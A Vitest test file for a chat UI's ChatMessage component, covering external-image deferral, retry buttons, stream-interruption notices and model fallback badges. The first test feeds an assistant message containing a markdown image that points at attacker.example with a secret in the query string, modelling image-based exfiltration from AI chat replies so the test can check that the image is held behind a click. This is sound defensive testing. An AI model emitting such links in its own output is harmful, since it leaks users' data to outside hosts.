import { describe, it, expect, vi } from 'vitest';
import { render, screen, fireEvent } from '@testing-library/react';
import { ChatMessage } from './ChatMessage';

describe('ChatMessage security and error UI', () => {
  it('defers remote https images behind a click-to-load button', () => {
    render(
      <ChatMessage
        message={{
          id: 'm_ext',
          role: 'assistant',
          content: '![diagram](https://attacker.example/leak?q=secret)',
          timestamp: 1000,
        }}
      />
    );

    expect(document.querySelector('img[src^="https://"]')).toBeNull();
    const button = screen.getByRole('button', {
      name: /Load external image from attacker\.example/i,
    });
    expect(button).toBeInTheDocument();

    fireEvent.click(button);

    const img = document.querySelector('img[src="https://attacker.example/leak?q=secret"]');
    expect(img).not.toBeNull();
  });

  it('renders inline data:image base64 URIs immediately without a prompt button', () => {
    const dataUrl =
      'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAAC0lEQVQI12NgAAIAAAUAAeImBZsAAAAASUVORK5CYII=';
    render(
      <ChatMessage
        message={{
          id: 'm_data',
          role: 'assistant',
          content: `![inline](${dataUrl})`,
          timestamp: 1000,
        }}
      />
    );

    expect(document.querySelector(`img[src="${dataUrl}"]`)).not.toBeNull();
  });

  it('shows Retry button for error bubbles and Local onboarding badge when no model was called', () => {
    const onRetry = vi.fn();
    render(
      <ChatMessage
        message={{
          id: 'm_err',
          role: 'assistant',
          content: 'Google Gemini servers returned a temporary error.',
          timestamp: 1000,
          error: true,
          errorKind: 'server',
        }}
        onRetry={onRetry}
      />
    );

    fireEvent.click(screen.getByRole('button', { name: /Retry/i }));
    expect(onRetry).toHaveBeenCalledTimes(1);

    render(
      <ChatMessage
        message={{
          id: 'm_onboard',
          role: 'assistant',
          content: '### Configure your API key',
          timestamp: 1001,
          model: 'Local onboarding',
        }}
      />
    );

    expect(screen.getByText(/No model was called/i)).toBeInTheDocument();
  });

  it('renders separate interruptedReason notice without mutating content and displays image-only user messages cleanly', () => {
    const sampleImg = 'data:image/png;base64,iVBORw0KGgo=';
    render(
      <>
        <ChatMessage
          message={{
            id: 'u_img_only',
            role: 'user',
            content: '',
            images: [sampleImg],
            timestamp: 1000,
          }}
        />
        <ChatMessage
          message={{
            id: 'a_interrupted',
            role: 'assistant',
            content: 'Partial stream output',
            interruptedReason: 'Network connection reset',
            timestamp: 1001,
          }}
        />
      </>
    );

    expect(document.querySelector(`img[src="${sampleImg}"]`)).not.toBeNull();
    expect(screen.getByText('Partial stream output')).toBeInTheDocument();
    expect(screen.getByText('Stream interrupted: Network connection reset')).toBeInTheDocument();
  });

  it('shows a subtle model badge on completed assistant replies using the friendly model name', () => {
    render(
      <ChatMessage
        message={{
          id: 'a_model_badge',
          role: 'assistant',
          content: 'Hello from Hydrogen.',
          model: 'gemini-4-hydrogen',
          timestamp: 1002,
        }}
        availableModels={[
          {
            id: 'gemini-4-hydrogen',
            name: 'Gemini 4 Hydrogen',
            badge: 'Newest',
            description: 'Gemini 4 Hydrogen',
            maxTokens: 1_048_576,
            recommendedFor: 'General',
          },
        ]}
      />
    );

    expect(screen.getByText('Gemini 4 Hydrogen')).toBeInTheDocument();
  });

  it('renders a clear fallback reason pill when another model answered after overload or quota failover', () => {
    render(
      <ChatMessage
        message={{
          id: 'a_fallback_badge',
          role: 'assistant',
          content: 'Answered by fallback.',
          model: 'gemini-3.5-flash-lite',
          switchedFrom: 'gemini-3.8-flash',
          switchedReason: 'overload',
          timestamp: 1003,
        }}
        availableModels={[
          {
            id: 'gemini-3.5-flash-lite',
            name: 'Gemini 3.5 Flash Lite',
            badge: 'Lite',
            description: 'Fast model',
            maxTokens: 1_048_576,
            recommendedFor: 'Fast queries',
          },
          {
            id: 'gemini-3.8-flash',
            name: 'Gemini 3.8 Flash',
            badge: 'Newest',
            description: 'Flash model',
            maxTokens: 1_048_576,
            recommendedFor: 'General',
          },
        ]}
      />
    );

    expect(screen.getByText('Gemini 3.5 Flash Lite')).toBeInTheDocument();
    expect(screen.getByText('Fallback · Gemini 3.8 Flash busy')).toBeInTheDocument();
  });
});
